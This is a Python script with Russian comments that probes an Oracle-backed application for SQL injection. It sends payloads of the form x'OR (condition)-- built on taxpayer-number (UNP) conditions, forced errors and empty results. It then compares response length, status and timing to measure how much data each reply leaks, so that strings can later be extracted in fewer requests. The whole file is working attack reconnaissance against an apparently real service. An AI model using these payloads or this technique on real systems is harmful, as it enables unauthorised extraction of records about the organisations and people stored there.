"""Разведка канала: сколько бит несёт один ответ.

Базовый оракул различает два исхода (совпадение / не найдено) — это один бит
на запрос. Если ответы различаются ещё и по длине или по классу ошибки,
то на запрос можно унести больше, а значит — прочитать строку целиком за
меньшее число обращений.

Проверяются:
  * длина ответа при разном числе совпавших строк (если приложение
    возвращает список, длина ответа зависит от числа строк);
  * длина ответа для ошибочного предиката (ORA-ошибка против пустой выборки);
  * поведение при UNION-инъекции (меняется ли длина ответа).

    python3 channel_probe.py
"""
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import rows  # noqa: E402
from rpc import build_frame  # noqa: E402

CASES = [
    ('одна строка', "UNP='100682474'"),
    ('широкий диапазон', "UNP BETWEEN '100000000' AND '199999999'"),
    ('префикс 100', "UNP LIKE '100%'"),
    ('префикс 1', "UNP LIKE '1%'"),
    ('несуществующий УНП', "UNP='999999999'"),
    ('ошибка деления', "UNP='100682474' AND 1/0=1"),
    ('ошибка приведения', "UNP='100682474' AND CAST('x' AS NUMBER)=1"),
    ('пустой результат', "UNP='100682474' AND 1=0"),
]


def send(payload):
    t0 = time.time()
    st, data, _ = rows.post(build_frame(rows.FIO, payload), timeout=30)
    return st, data, time.time() - t0


def main():
    print('%-24s %-6s %-6s %-6s %s' % ('случай', 'статус', 'байт', 'сек', 'хвост ответа'))
    for title, cond in CASES:
        payload = "x'OR (%s)--" % cond
        if len(payload.encode('utf-8')) > rows.MAX_PAYLOAD:
            print('%-24s превышен лимит payload (%d B)' % (title, len(payload.encode('utf-8'))))
            continue
        try:
            st, data, sec = send(payload)
        except Exception as e:  # noqa: BLE001
            print('%-24s ОШИБКА %s' % (title, type(e).__name__))
            continue
        tail = data[-90:].decode('utf-8', 'replace').replace('\n', ' ')
        print('%-24s %-6d %-6d %-6.2f %s' % (title, st, len(data), sec, tail))
        sys.stdout.flush()
        time.sleep(0.5)


if __name__ == '__main__':
    main()
